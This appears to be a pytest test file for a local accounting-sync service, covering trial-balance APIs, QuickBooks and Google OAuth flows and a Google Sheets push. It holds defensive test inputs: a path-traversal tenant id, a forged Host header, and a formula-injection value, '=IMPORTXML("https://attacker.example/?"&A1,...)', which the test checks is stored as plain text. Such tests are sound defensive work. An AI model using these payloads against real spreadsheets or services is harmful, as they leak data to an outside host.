import json
from urllib.parse import parse_qs, urlparse

import httpx
from starlette.testclient import TestClient

from conftest import PORT, REALM
from yoraito_core.exchange.app import create_app as create_exchange
from yoraito_sync.demo import load_demo


def test_health_is_open_data_is_not(daemon):
    assert daemon.get("/api/health").json()["ok"] is True
    assert daemon.get("/api/v1/tenants").status_code == 401
    assert daemon.get("/api/v1/tenants", headers={"Host": "evil.example:8765"}).status_code == 403


def test_trial_balance_json(api, services):
    load_demo(services.store)
    body = api.get("/api/v1/tenants/demo/trial-balance").json()
    assert body["as_of"] == "2026-10-31" and body["currency"] == "USD"
    assert len(body["rows"]) == 8
    assert round(sum(r["debit"] for r in body["rows"]), 2) == 97550.25
    assert round(sum(r["credit"] for r in body["rows"]), 2) == 97550.25
    checking = body["rows"][0]
    assert (checking["account_code"], checking["net"]) == ("1000", 48150.25)
    assert api.get("/api/v1/tenants/nope/trial-balance").status_code == 404
    assert api.get("/api/v1/tenants/..%2F..%2Fx/trial-balance").status_code == 404


def test_snapshots_and_diff(api, services):
    a, _ = load_demo(services.store, 1)
    b, _ = load_demo(services.store, 2)
    assert [s["snapshot_id"] for s in api.get("/api/v1/tenants/demo/snapshots", params={"dataset": "trial_balance"}).json()["snapshots"]] == [a.snapshot_id, b.snapshot_id]
    changes = api.get("/api/v1/tenants/demo/trial-balance/diff",
                      params={"from_snapshot": a.snapshot_id, "to_snapshot": b.snapshot_id}).json()["changes"]
    assert {c["account_id"]: c["delta"] for c in changes} == {"35": -250.0, "7": 250.0}
    old = api.get("/api/v1/tenants/demo/trial-balance", params={"snapshot": a.snapshot_id}).json()
    assert old["rows"][0]["debit"] == 48150.25


def test_powerquery_code(api, key):
    body = api.get("/api/v1/excel/powerquery", params={"tenant_id": "demo"}).json()
    assert key in body["key_query"]
    assert 'RelativePath = "api/v1/tenants/demo/trial-balance"' in body["trial_balance_query"]
    assert key not in body["trial_balance_query"]


def test_byo_login_then_pull(api, services, cloud):
    services.secrets.set("qbo:byo-app", json.dumps({"client_id": "user-app", "client_secret": "user-secret"}))
    url = api.post("/api/v1/qbo/connect", json={"mode": "byo", "environment": "sandbox"}).json()["authorize_url"]
    q = parse_qs(urlparse(url).query)
    assert q["client_id"] == ["user-app"] and q["redirect_uri"] == ["https://relay.example/qbo.html"]
    state = q["state"][0]
    # The relay page forwards Intuit's query string unchanged to the daemon.
    page = api.get("/oauth/qbo/callback", params={"code": "c", "state": state, "realmId": REALM})
    assert page.status_code == 200 and "Cobalt &lt;Ridge&gt;" in page.text
    exchange = next(r for r in cloud.requests if r.url.host == "oauth.platform.intuit.com")
    assert parse_qs(exchange.content.decode())["redirect_uri"] == ["https://relay.example/qbo.html"]
    assert "qbo-access" not in json.dumps(services.secrets._values)
    replay = api.get("/oauth/qbo/callback", params={"code": "c", "state": state, "realmId": REALM})
    assert replay.status_code == 400

    pulled = api.post(f"/api/v1/qbo/{REALM}/pull/trial-balance", json={"as_of": "2026-10-31"}).json()
    assert pulled["created"] and pulled["snapshot"]["row_count"] == 8
    assert api.get(f"/api/v1/tenants/qbo-{REALM}/trial-balance").json()["rows"][0]["account_name"] == "Checking"


def test_hosted_login_end_to_end(api, services, cloud):
    url = api.post("/api/v1/qbo/connect", json={"mode": "hosted", "environment": "sandbox"}).json()["authorize_url"]
    q = parse_qs(urlparse(url).query)
    assert q["client_id"] == ["yoraito-app"] and q["redirect_uri"] == ["https://auth.example/qbo/callback"]
    # Intuit sends the browser to the hosted exchange ...
    exchange = TestClient(create_exchange("yoraito-app", "yoraito-secret", "https://auth.example",
                                          http=httpx.Client(transport=httpx.MockTransport(cloud))),
                          base_url="https://auth.example", follow_redirects=False)
    hop = exchange.get("/qbo/callback", params={"code": "c", "state": q["state"][0], "realmId": REALM})
    location = urlparse(hop.headers["location"])
    assert location.netloc == f"127.0.0.1:{PORT}"
    assert "qbo-access" not in hop.headers["location"]
    # ... which sends it back to this daemon with the sealed tokens.
    page = api.get(location.path + "?" + location.query)
    assert page.status_code == 200, page.text
    connection = json.loads(services.secrets.get(f"qbo:{REALM}:connection"))
    assert connection["mode"] == "hosted" and connection["refresh_token"] == "qbo-refresh"
    assert api.get(location.path + "?" + location.query).status_code == 400


def test_hosted_return_with_forged_state_is_refused(api):
    assert api.get("/oauth/qbo/hosted", params={"state": "v1.forged.8765.AAAA", "sealed": "s1.a.b.c"}).status_code == 400


def test_google_login_and_sheets_push(api, services, cloud):
    load_demo(services.store)
    url = api.post("/api/v1/google/connect").json()["authorize_url"]
    q = parse_qs(urlparse(url).query)
    assert q["scope"] == ["https://www.googleapis.com/auth/drive.file"]
    assert q["code_challenge_method"] == ["S256"]
    assert q["redirect_uri"] == [f"http://127.0.0.1:{PORT}/oauth/google/callback"]
    page = api.get("/oauth/google/callback", params={"code": "g-code", "state": q["state"][0]})
    assert page.status_code == 200
    token_call = next(r for r in cloud.requests if r.url.host == "oauth2.googleapis.com")
    assert "code_verifier" in parse_qs(token_call.content.decode())

    result = api.post("/api/v1/tenants/demo/sheets/push", json={}).json()
    assert result == {"spreadsheet_id": "sheet123", "url": "https://docs.google.com/spreadsheets/d/sheet123/edit", "rows": 8}
    writes = [w for w in cloud.sheets_writes if w["path"].endswith("/values:batchUpdate")]
    raw, formulas = writes
    assert raw["body"]["valueInputOption"] == "RAW"
    assert formulas["body"]["valueInputOption"] == "USER_ENTERED"
    data_rows = raw["body"]["data"][0]["values"]
    assert data_rows[3] == ["Account code", "Account", "Type", "Debit", "Credit", "Net", "Source"]
    assert data_rows[4][:4] == ["1000", "Checking", "Bank", 48150.25]
    links = formulas["body"]["data"][1]["values"]
    assert links[0][0].startswith('=HYPERLINK("http://127.0.0.1:8765/drill/tb/demo/')
    assert formulas["body"]["data"][0]["values"][0][3] == "=SUM(D5:D12)"


def test_formula_text_in_source_data_stays_text(api, services, cloud):
    from datetime import date
    from decimal import Decimal

    from yoraito_core.ledger import to_table

    row = {"tenant_id": "evil", "source_system": "quickbooks", "as_of": date(2026, 10, 31), "account_id": "1",
           "account_name": '=IMPORTXML("https://attacker.example/?"&A1,"//x")', "debit": Decimal(1),
           "credit": Decimal(1), "currency": "USD", "source_ref": "x"}
    services.store.write("evil", "trial_balance", to_table("trial_balance", [row]), {})
    services.secrets.set("google:connection", json.dumps({"refresh_token": "g-refresh"}))
    api.post("/api/v1/tenants/evil/sheets/push", json={})
    writes = [w for w in cloud.sheets_writes if w["path"].endswith("/values:batchUpdate")]
    raw, formulas = writes
    assert raw["body"]["valueInputOption"] == "RAW"
    assert raw["body"]["data"][0]["values"][4][1].startswith("=IMPORTXML")
    assert "IMPORTXML" not in json.dumps(formulas["body"])


def test_browser_session_and_drill_page(daemon, api, services):
    info, _ = load_demo(services.store)
    path = f"/drill/tb/demo/{info.snapshot_id}/35"
    assert daemon.get(path, headers={"X-Yoraito-Key": ""}).status_code == 401
    session_url = urlparse(api.post("/api/v1/session-code").json()["url"])
    browser = TestClient(daemon.app, base_url=f"http://127.0.0.1:{PORT}", follow_redirects=False)
    landing = browser.get(session_url.path + "?" + session_url.query)
    assert landing.status_code == 303
    cookie = landing.headers["set-cookie"]
    assert "HttpOnly" in cookie and "SameSite=lax" in cookie
    page = browser.get(path)
    assert page.status_code == 200 and "48,150.25" in page.text and "qbo:reports/TrialBalance" in page.text
    assert browser.get(session_url.path + "?" + session_url.query).status_code == 400
